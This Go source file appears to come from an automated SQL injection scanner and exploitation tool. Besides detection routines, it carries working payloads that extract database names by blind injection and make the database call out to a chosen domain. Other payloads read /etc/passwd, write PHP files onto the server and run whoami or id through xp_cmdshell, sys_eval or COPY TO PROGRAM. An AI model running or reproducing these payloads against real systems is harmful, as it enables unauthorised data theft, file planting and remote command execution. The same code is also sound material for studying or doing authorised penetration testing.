package main

import (
	"context"
	"fmt"
	"strings"
	"time"
)

func sqlErrorMatch(text string) (string, bool) {
	patterns := cachedCompiled("sql_errors", func() []namedRegex { return compiledNamed(sqlErrorPatterns) })
	return matchNamed(patterns, text)
}

func sqliSendPayloads() []string {
	out := append([]string{}, sqlErrorPayloads...)
	out = append(out, seedRaws("sqli", "", "error")...)
	return dedupeStrings(out)
}

func baselineResp(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any) *httpResult {
	val := "1"
	if !post {
		val = "1"
	}
	return sendProbe(ctx, s, rawURL, param, val, post, data)
}

func requireReachable(r *httpResult) error {
	if respOK(r) {
		return nil
	}
	if r == nil {
		return codedError{msg: "目标不可达", code: "command_failed"}
	}
	if r.Err != nil {
		return codedError{msg: "目标不可达: " + r.Err.Error(), code: "command_failed"}
	}
	return codedError{msg: "目标无响应", code: "command_failed"}
}

func boolPairScore(base, rt, rf *httpResult) (bool, string) {
	if !respOK(rt) || !respOK(rf) {
		return false, ""
	}
	statusDiff := rt.Status != rf.Status
	lenDiff := absInt(len(rt.Body) - len(rf.Body))
	sim := bodySimilarity(rt.Text, rf.Text)
	if !statusDiff && lenDiff <= 40 && sim >= 0.985 {
		return false, ""
	}
	trueNearBase := similarResponse(rt, base)
	falseNearBase := similarResponse(rf, base)
	if statusDiff || sim < 0.95 || (trueNearBase != falseNearBase) {
		return true, fmt.Sprintf("true/false 响应存在差异: status=%d/%d len=%d/%d sim=%.3f", rt.Status, rf.Status, len(rt.Body), len(rf.Body), sim)
	}
	return false, ""
}

func sqliScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	baseBody := base.Text
	_, baseHasErr := sqlErrorMatch(baseBody)

	res := newResult("sqlcheck", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["dbms"] = ""
	res["type"] = ""
	res["payload"] = ""

	// 1. Error-based.
	for _, payload := range sqliSendPayloads() {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		if dbms, ok := sqlErrorMatch(r.Text); ok && (!baseHasErr || !similarResponse(base, r)) {
			res["dbms"] = dbms
			res["type"] = "error"
			res["payload"] = payload
			res["vulnerable"] = true
			addFinding(res, findingSpec{
				Type: "error", Severity: "high", Title: "SQL 注入（报错型）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        fmt.Sprintf("DBMS=%s; 响应包含 SQL 错误特征: %s", dbms, respPreview(r, 120)),
				ConfidenceScore: 0.88,
			})
			break
		}
	}

	// 2. Boolean-based.
	if v, _ := res["vulnerable"].(bool); !v {
		for i := 0; i < len(sqlBoolTruePayloads) && i < len(sqlBoolFalsePayloads); i++ {
			tp, fp := sqlBoolTruePayloads[i], sqlBoolFalsePayloads[i]
			rt := sendProbe(ctx, s, rawURL, param, tp, post, data)
			rf := sendProbe(ctx, s, rawURL, param, fp, post, data)
			if ok, ev := boolPairScore(base, rt, rf); ok {
				res["type"] = "boolean"
				res["payload"] = tp
				res["vulnerable"] = true
				addFinding(res, findingSpec{
					Type: "boolean", Severity: "high", Title: "SQL 注入（布尔盲注）",
					URL: rawURL, Param: param, Payload: tp,
					Evidence: ev, ConfidenceScore: 0.72,
					Details: map[string]any{"true_payload": tp, "false_payload": fp},
				})
				break
			}
		}
	}

	// 3. Time-based.
	if v, _ := res["vulnerable"].(bool); !v {
		baseDur := durationOf(base)
		durations := []time.Duration{baseDur}
		if r2 := sendProbe(ctx, s, rawURL, param, "1", post, data); respOK(r2) {
			durations = append(durations, durationOf(r2))
		}
		med := medianDuration(durations)
		dbmsOrder := []string{"mysql", "postgresql", "mssql", "oracle", "sqlite"}
		found := false
		for _, dbms := range dbmsOrder {
			if found {
				break
			}
			for _, payload := range sqlTimePayloads[dbms] {
				r := sendProbe(ctx, s, rawURL, param, payload, post, data)
				if !respOK(r) {
					continue
				}
				elapsed := durationOf(r)
				if elapsed >= med+1600*time.Millisecond && elapsed >= 1800*time.Millisecond {
					res["dbms"] = strings.ToUpper(dbms)
					res["type"] = "time"
					res["payload"] = payload
					res["vulnerable"] = true
					addFinding(res, findingSpec{
						Type: "time", Severity: "high", Title: "SQL 注入（时间盲注）",
						URL: rawURL, Param: param, Payload: payload,
						Evidence:        fmt.Sprintf("延迟 %.2fs（基线 %.2fs）", elapsed.Seconds(), med.Seconds()),
						ConfidenceScore: 0.75,
					})
					found = true
					break
				}
			}
		}
	}

	// 4. Union marker reflection (only when still negative).
	if v, _ := res["vulnerable"].(bool); !v {
		token := "aimy" + randomID(8)
		partA, partB := token[:4], token[4:]
		unionPayloads := []struct {
			payload string
			dbms    string
		}{
			{fmt.Sprintf("' UNION SELECT CONCAT('%s','%s')-- -", partA, partB), "MySQL"},
			{fmt.Sprintf("' UNION SELECT '%s'+'%s'-- -", partA, partB), "MSSQL"},
			{fmt.Sprintf("' UNION SELECT '%s'||'%s'-- -", partA, partB), "PostgreSQL"},
		}
		baseHasToken := strings.Contains(baseBody, token)
		for _, up := range unionPayloads {
			r := sendProbe(ctx, s, rawURL, param, up.payload, post, data)
			if !respOK(r) || baseHasToken {
				continue
			}
			if strings.Contains(r.Text, token) {
				res["dbms"] = up.dbms
				res["type"] = "union"
				res["payload"] = up.payload
				res["vulnerable"] = true
				addFinding(res, findingSpec{
					Type: "union", Severity: "high", Title: "SQL 注入（UNION 回显）",
					URL: rawURL, Param: param, Payload: up.payload,
					Evidence:        "响应中出现 UNION 拼接标记 " + token,
					ConfidenceScore: 0.85,
				})
				break
			}
		}
	}

	if v, _ := res["vulnerable"].(bool); v {
		res["confirmed"] = true
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func sqliScanRun(ctx context.Context, args callArgs) (any, error) { return sqliScan(ctx, args) }

func sqliBlindScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("sqli-blind", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["injection_type"] = ""
	res["true_payload"] = ""
	res["false_payload"] = ""
	res["confirmed"] = false
	res["extracted"] = map[string]any{}

	// Boolean oracle.
	var trueP string
	for i := 0; i < len(sqlBoolTruePayloads) && i < len(sqlBoolFalsePayloads); i++ {
		tp, fp := sqlBoolTruePayloads[i], sqlBoolFalsePayloads[i]
		rt := sendProbe(ctx, s, rawURL, param, tp, post, data)
		rf := sendProbe(ctx, s, rawURL, param, fp, post, data)
		if ok, ev := boolPairScore(base, rt, rf); ok {
			trueP = tp
			res["injection_type"] = "boolean"
			res["true_payload"] = tp
			res["false_payload"] = fp
			res["confirmed"] = true
			addFinding(res, findingSpec{
				Type: "boolean_blind", Severity: "high", Title: "SQL 布尔盲注",
				URL: rawURL, Param: param, Payload: tp, Evidence: ev, ConfidenceScore: 0.72,
			})
			break
		}
	}
	// Time oracle.
	if !args.boolv("skip_time") {
		baseDur := durationOf(base)
		if trueP == "" {
			for _, dbms := range []string{"mysql", "postgresql", "mssql", "oracle"} {
				for _, payload := range sqlTimePayloads[dbms] {
					r := sendProbe(ctx, s, rawURL, param, payload, post, data)
					if !respOK(r) {
						continue
					}
					elapsed := durationOf(r)
					if elapsed >= baseDur+1600*time.Millisecond && elapsed >= 1800*time.Millisecond {
						res["injection_type"] = "time"
						res["true_payload"] = payload
						res["confirmed"] = true
						addFinding(res, findingSpec{
							Type: "time_blind", Severity: "high", Title: "SQL 时间盲注",
							URL: rawURL, Param: param, Payload: payload,
							Evidence:        fmt.Sprintf("延迟 %.2fs（基线 %.2fs）", elapsed.Seconds(), baseDur.Seconds()),
							ConfidenceScore: 0.75,
						})
						break
					}
				}
				if tp, _ := res["true_payload"].(string); tp != "" && tp != trueP && trueP == "" {
					trueP = tp
					break
				}
			}
		}
	}
	// Best-effort boolean extraction of MySQL database() when boolean oracle works.
	if res["injection_type"] == "boolean" && trueP != "" && args.str("extract", "") != "none" {
		ext := map[string]any{}
		// Confirm the oracle maps responses: true payload should be closer to baseline.
		probeCond := func(cond string) (bool, bool) {
			payload := fmt.Sprintf("%s' AND (%s)-- -", strings.TrimSuffix(trueP, "' AND '1'='1"), cond)
			payload = "1' AND (" + cond + ")-- -"
			rt := sendProbe(ctx, s, rawURL, param, payload, post, data)
			rf := sendProbe(ctx, s, rawURL, param, payload+" AND (1=2)", post, data)
			if !respOK(rt) || !respOK(rf) {
				return false, false
			}
			simTrue := bodySimilarity(base.Text, rt.Text)
			simFalse := bodySimilarity(base.Text, rf.Text)
			simPair := bodySimilarity(rt.Text, rf.Text)
			if simPair >= 0.99 {
				return false, false
			}
			return simTrue > simFalse, true
		}
		length := 0
		for _, mid := range []int{8, 4, 2, 1} {
			candidate := length + mid
			ok, valid := probeCond(fmt.Sprintf("(SELECT LENGTH(database()))>=%d", candidate))
			if !valid {
				break
			}
			if ok {
				length = candidate
			}
		}
		if length > 0 && length <= 64 {
			ext["database_length"] = length
			var sb strings.Builder
			for pos := 1; pos <= min(length, 12); pos++ {
				lo, hi := 32, 126
				for lo < hi {
					mid := (lo + hi) / 2
					ok, valid := probeCond(fmt.Sprintf("ASCII(SUBSTRING(database(),%d,1))>%d", pos, mid))
					if !valid {
						break
					}
					if ok {
						lo = mid + 1
					} else {
						hi = mid
					}
				}
				if lo < 32 || lo > 126 {
					break
				}
				sb.WriteByte(byte(lo))
			}
			if sb.Len() > 0 {
				ext["database_prefix"] = sb.String()
			}
		}
		res["extracted"] = ext
	}
	return finishResult(res), nil
}

func sqliBlindRun(ctx context.Context, args callArgs) (any, error) { return sqliBlindScan(ctx, args) }

func sqliOobRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	domain := strings.TrimSpace(args.str("domain", "oob.local"))
	if domain == "" || len(domain) > 253 || strings.ContainsAny(domain, " \t\r\n") {
		return nil, invalidArgs("domain 无效")
	}
	base := s.get(ctx, rawURL, nil)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	baseHasErr := false
	if _, ok := sqlErrorMatch(base.Text); ok {
		baseHasErr = true
	}
	payloads := []struct {
		DBMS    string `json:"dbms"`
		Payload string `json:"payload"`
	}{
		{"MySQL", fmt.Sprintf(`1' AND LOAD_FILE('\\\\%s\\a')-- -`, domain)},
		{"MySQL", fmt.Sprintf(`1' UNION SELECT LOAD_FILE(CONCAT('\\\\%s\\a'))-- -`, domain)},
		{"MSSQL", fmt.Sprintf(`1'; EXEC master..xp_dirtree '\\%s\a'-- -`, domain)},
		{"MSSQL", fmt.Sprintf(`1'; EXEC master..xp_fileexist '\\%s\a'-- -`, domain)},
		{"PostgreSQL", fmt.Sprintf(`1'; COPY (SELECT '') TO PROGRAM 'nslookup %s'-- -`, domain)},
		{"Oracle", fmt.Sprintf(`1' AND UTL_HTTP.request('http://%s/') IS NOT NULL-- -`, domain)},
		{"Oracle", fmt.Sprintf(`1' AND UTL_INADDR.get_host_address('%s') IS NOT NULL-- -`, domain)},
	}
	res := newResult("sqli-oob", rawURL)
	res["domain"] = domain
	res["parameter"] = param
	res["callbacks_observed"] = false
	res["note"] = "OOB 需要外部 DNS/HTTP 监听服务接收回连；此处返回已发送载荷与即时报错证据"
	var attempts []map[string]any
	for _, p := range payloads {
		r := sendProbe(ctx, s, rawURL, param, p.Payload, false, nil)
		attempt := map[string]any{"dbms": p.DBMS, "payload": p.Payload, "status": 0}
		if respOK(r) {
			attempt["status"] = r.Status
			if dbms, ok := sqlErrorMatch(r.Text); ok && !baseHasErr {
				attempt["error_evidence"] = dbms
				addFinding(res, findingSpec{
					Type: "sqli_oob_error", Severity: "high", Title: "SQL OOB 载荷触发数据库报错",
					URL: rawURL, Param: param, Payload: p.Payload,
					Evidence: fmt.Sprintf("DBMS=%s 错误响应", dbms), ConfidenceScore: 0.55,
				})
			}
		}
		attempts = append(attempts, attempt)
	}
	res["attempts"] = attempts
	res["payloads_tried"] = len(attempts)
	return finishResult(res), nil
}

func sqliSecondOrderRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	_, baseHasErr := sqlErrorMatch(base.Text)
	if r := sendProbe(ctx, s, rawURL, param, randomID(8), post, data); respOK(r) {
		if _, ok := sqlErrorMatch(r.Text); ok {
			baseHasErr = true
		}
	}
	storePayloads := []string{
		"1'", "'", `1'; SELECT 1-- -`, "1' OR '1'='1", `1' AND 1=CONVERT(int, @@version)-- -`,
	}
	triggerPaths := []string{"", "/", "/index.php", "/admin", "/list", "/search", "/profile", "/detail", "/api/data"}
	res := newResult("sqli-second-order", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["attempts"] = []map[string]any{}
	for _, payload := range storePayloads {
		sendProbe(ctx, s, rawURL, param, payload, post, data)
		// Trigger rendering on the same endpoint and common pages.
		for _, tp := range triggerPaths {
			target := rawURL
			if tp != "" && tp != "/" {
				target = strings.TrimRight(rawURL, "/") + tp
			}
			r := s.get(ctx, target, nil)
			if !respOK(r) {
				continue
			}
			if dbms, ok := sqlErrorMatch(r.Text); ok && !baseHasErr {
				addFinding(res, findingSpec{
					Type: "second_order_sqli", Severity: "high",
					Title: "二阶 SQL 注入（存储后触发）",
					URL:   target, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("二次渲染触发 %s 数据库错误", dbms),
					ConfidenceScore: 0.75,
				})
				res["attempts"] = append(res["attempts"].([]map[string]any), map[string]any{
					"payload": payload, "trigger": target, "dbms": dbms,
				})
				return finishResult(res), nil
			}
			if !similarResponse(base, r) && strings.Contains(strings.ToLower(r.Text), "sql") && !strings.Contains(strings.ToLower(base.Text), "sql") {
				addFinding(res, findingSpec{
					Type: "second_order_sqli", Severity: "medium",
					Title: "二阶 SQL 注入候选（响应异常）",
					URL:   target, Param: param, Payload: payload,
					Evidence:        "存储后二次响应差异并出现 sql 关键字",
					ConfidenceScore: 0.45,
				})
			}
		}
	}
	res["count"] = len(res["findings"].([]map[string]any))
	if res["count"].(int) == 0 {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func sqliWeaponizeRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("sqli-weaponize", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["boolean_oracle"] = false
	res["extracted"] = map[string]any{}
	res["technique"] = ""

	// Confirm boolean oracle with a canonical pair.
	trueBase := sendProbe(ctx, s, rawURL, param, "1' AND '1'='1'-- -", post, data)
	falseBase := sendProbe(ctx, s, rawURL, param, "1' AND '1'='2'-- -", post, data)
	oracleOK, _ := boolPairScore(base, trueBase, falseBase)
	if !oracleOK {
		// Try numeric context variants.
		trueBase = sendProbe(ctx, s, rawURL, param, "1 AND 1=1", post, data)
		falseBase = sendProbe(ctx, s, rawURL, param, "1 AND 1=2", post, data)
		oracleOK, _ = boolPairScore(base, trueBase, falseBase)
	}
	if !oracleOK {
		res["error"] = "未检测到布尔盲注 oracle"
		return finishResult(res), nil
	}
	res["boolean_oracle"] = true
	res["technique"] = "boolean_blind"
	addFinding(res, findingSpec{
		Type: "boolean_blind", Severity: "high", Title: "SQL 布尔盲注 oracle 可用",
		URL: rawURL, Param: param, Evidence: "true/false 响应可区分",
		ConfidenceScore: 0.7,
	})
	trueResp := trueBase
	falseResp := falseBase
	// probe evaluates a boolean condition; returns (true if condition true, valid).
	probe := func(cond string) (bool, bool) {
		tp := "1' AND (" + cond + ")-- -"
		fp := "1' AND NOT (" + cond + ")-- -"
		rt := sendProbe(ctx, s, rawURL, param, tp, post, data)
		rf := sendProbe(ctx, s, rawURL, param, fp, post, data)
		if !respOK(rt) || !respOK(rf) {
			return false, false
		}
		if similarResponse(rt, rf) {
			return false, false
		}
		st := bodySimilarity(trueResp.Text, rt.Text)
		sf := bodySimilarity(falseResp.Text, rt.Text)
		stf := bodySimilarity(trueResp.Text, rf.Text)
		sff := bodySimilarity(falseResp.Text, rf.Text)
		if (st+sf) == 0 && (stf+sff) == 0 {
			return false, false
		}
		scoreTrue := st - sf
		scoreFalse := stf - sff
		if scoreTrue > scoreFalse {
			return true, true
		}
		return false, true
	}
	ext := map[string]any{}
	// Binary-search database() length.
	lo, hi := 0, 1
	length := 0
	if ok, valid := probe("LENGTH(database())>0"); valid && ok {
		for hi < 64 {
			ok2, valid2 := probe(fmt.Sprintf("LENGTH(database())>%d", hi))
			if !valid2 {
				break
			}
			if !ok2 {
				break
			}
			lo = hi
			hi *= 2
		}
		if hi > 64 {
			hi = 64
		}
		for lo < hi {
			mid := (lo + hi + 1) / 2
			okm, validm := probe(fmt.Sprintf("LENGTH(database())>=%d", mid))
			if !validm {
				break
			}
			if okm {
				lo = mid
			} else {
				hi = mid - 1
			}
		}
		length = lo
	}
	if length <= 0 || length > 64 {
		ext["note"] = "未能确定 database() 长度"
		res["extracted"] = ext
		return finishResult(res), nil
	}
	ext["database_length"] = length
	var sb strings.Builder
	maxPos := length
	if maxPos > 16 {
		maxPos = 16
	}
	for pos := 1; pos <= maxPos; pos++ {
		l, h := 32, 126
		for l < h {
			mid := (l + h) / 2
			ok, valid := probe(fmt.Sprintf("ASCII(SUBSTRING(database(),%d,1))>%d", pos, mid))
			if !valid {
				break
			}
			if ok {
				l = mid + 1
			} else {
				h = mid
			}
		}
		if l < 32 || l > 126 {
			break
		}
		sb.WriteByte(byte(l))
	}
	ext["database_prefix"] = sb.String()
	res["extracted"] = ext
	addEvidence(res, "提取 database() 前缀: "+sb.String(), 0.8)
	return finishResult(res), nil
}

func sqliRceRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	mode := args.str("mode", "auto")
	readPath := args.str("path", "/etc/passwd")
	writePath := args.str("write_path", "")
	fetchBase := strings.TrimRight(args.str("fetch_base", ""), "/")
	dbms := strings.ToLower(args.str("dbms", "mysql"))
	switch dbms {
	case "mysql", "mssql", "postgresql":
	default:
		return nil, invalidArgs("dbms 仅支持 mysql/mssql/postgresql")
	}
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("sqli-rce", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["mode"] = mode
	res["dbms"] = dbms
	res["attempts"] = []map[string]any{}
	runRead := mode == "auto" || mode == "read"
	runWrite := (mode == "auto" || mode == "write") && writePath != ""
	runCmd := mode == "auto" || mode == "cmd"

	type attempt struct {
		Kind     string `json:"kind"`
		Payload  string `json:"payload"`
		Status   int    `json:"status,omitempty"`
		Matched  bool   `json:"matched"`
		Evidence string `json:"evidence,omitempty"`
	}
	var attempts []attempt
	checkEvidence := func(body string) string {
		if strings.Contains(body, "root:x:0:0:") || strings.Contains(body, "root:") && strings.Contains(body, "/bin/") {
			return "发现 /etc/passwd 内容"
		}
		if strings.Contains(body, "[fonts]") || strings.Contains(body, "[extensions]") {
			return "发现 win.ini 内容"
		}
		if m, _ := matchList(cmdiPatternList(), body); m != "" {
			return "命令输出特征: " + m
		}
		return ""
	}
	if runRead {
		var payloads []string
		switch dbms {
		case "mysql":
			payloads = []string{
				fmt.Sprintf("' UNION SELECT LOAD_FILE('%s')-- -", readPath),
				fmt.Sprintf("'-1' UNION SELECT 1,LOAD_FILE('%s')-- -", readPath),
				fmt.Sprintf("' AND (SELECT LOAD_FILE('%s')) IS NOT NULL-- -", readPath),
			}
		case "mssql":
			payloads = []string{
				fmt.Sprintf("'; EXEC xp_cmdshell 'type %s'-- -", readPath),
				fmt.Sprintf("' UNION SELECT CAST((SELECT TOP 1 name FROM sys.databases) AS varchar)-- -"),
			}
		case "postgresql":
			payloads = []string{
				fmt.Sprintf("' UNION SELECT pg_read_file('%s')-- -", readPath),
				fmt.Sprintf("'; COPY (SELECT pg_read_file('%s')) TO PROGRAM 'cat'-- -", readPath),
			}
		}
		for _, payload := range payloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			a := attempt{Kind: "read", Payload: payload}
			if respOK(r) {
				a.Status = r.Status
				if ev := checkEvidence(r.Text); ev != "" {
					a.Matched = true
					a.Evidence = ev
					addFinding(res, findingSpec{
						Type: "sqli_file_read", Severity: "high", Title: "SQL 注入文件读取",
						URL: rawURL, Param: param, Payload: payload, Evidence: ev + ": " + respPreview(r, 100),
						ConfidenceScore: 0.85,
					})
				}
			}
			attempts = append(attempts, a)
			if a.Matched {
				break
			}
		}
	}
	if runWrite && len(attempts) == 0 || runWrite && !res["vulnerable"].(bool) {
		writePath := writePath
		var payloads []string
		switch dbms {
		case "mysql":
			payloads = []string{
				fmt.Sprintf("' UNION SELECT '<?php echo \"aimy_%s\"; ?>' INTO OUTFILE '%s'-- -", randomID(6), writePath),
				fmt.Sprintf("' INTO OUTFILE '%s' FIELDS TERMINATED BY '' LINES STARTING BY '<?php echo \"aimy_%s\"; ?>'-- -", writePath, randomID(6)),
			}
		case "mssql":
			payloads = []string{fmt.Sprintf("'; EXEC xp_cmdshell 'echo ^<?php echo 1; ?^> > %s'-- -", writePath)}
		case "postgresql":
			payloads = []string{fmt.Sprintf("'; COPY (SELECT '<?php echo 1; ?>') TO '%s'-- -", writePath)}
		}
		for _, payload := range payloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			a := attempt{Kind: "write", Payload: payload}
			if respOK(r) {
				a.Status = r.Status
				low := strings.ToLower(r.Text)
				noErr := !strings.Contains(low, "error") && !strings.Contains(low, "denied") && !strings.Contains(low, "failed")
				if noErr && r.Status < 500 {
					a.Matched = true
					a.Evidence = "写入请求未报错"
					if fetchBase != "" {
						guessed := fetchBase + "/" + strings.TrimLeft(writePath, "/")
						if fr := s.get(ctx, guessed, nil); respOK(fr) && strings.Contains(fr.Text, "<?php") {
							a.Evidence = "写入后可通过 HTTP 访问: " + guessed
						}
					}
					addFinding(res, findingSpec{
						Type: "sqli_file_write", Severity: "high", Title: "SQL 注入文件写入",
						URL: rawURL, Param: param, Payload: payload, Evidence: a.Evidence,
						ConfidenceScore: 0.65,
					})
				}
			}
			attempts = append(attempts, a)
			if a.Matched {
				break
			}
		}
	}
	if runCmd && !res["vulnerable"].(bool) {
		var payloads []string
		switch dbms {
		case "mysql":
			payloads = []string{"'; SELECT sys_eval('id')-- -", "'; SELECT sys_exec('id')-- -"}
		case "mssql":
			payloads = []string{"'; EXEC xp_cmdshell 'whoami'-- -", "'; EXEC master..xp_cmdshell 'whoami'-- -"}
		case "postgresql":
			payloads = []string{"'; COPY (SELECT '') TO PROGRAM 'id'-- -", "'; CREATE TEMP TABLE t(c text); COPY t FROM PROGRAM 'whoami';-- -"}
		}
		for _, payload := range payloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			a := attempt{Kind: "cmd", Payload: payload}
			if respOK(r) {
				a.Status = r.Status
				if ev := checkEvidence(r.Text); ev != "" {
					a.Matched = true
					a.Evidence = ev
					addFinding(res, findingSpec{
						Type: "sqli_rce", Severity: "critical", Title: "SQL 注入命令执行",
						URL: rawURL, Param: param, Payload: payload, Evidence: ev,
						ConfidenceScore: 0.8,
					})
				}
			}
			attempts = append(attempts, a)
			if a.Matched {
				break
			}
		}
	}
	out := make([]map[string]any, 0, len(attempts))
	for _, a := range attempts {
		m := map[string]any{"kind": a.Kind, "payload": a.Payload, "matched": a.Matched}
		if a.Status != 0 {
			m["status"] = a.Status
		}
		if a.Evidence != "" {
			m["evidence"] = a.Evidence
		}
		out = append(out, m)
	}
	res["attempts"] = out
	res["tested"] = len(out)
	return finishResult(res), nil
}

func cmdiPatternList() []string {
	out := make([]string, 0, len(cmdiIndicators))
	for _, p := range cmdiIndicators {
		out = append(out, p.Re)
	}
	return out
}

func sqliTools() []toolDef {
	return []toolDef{}
}
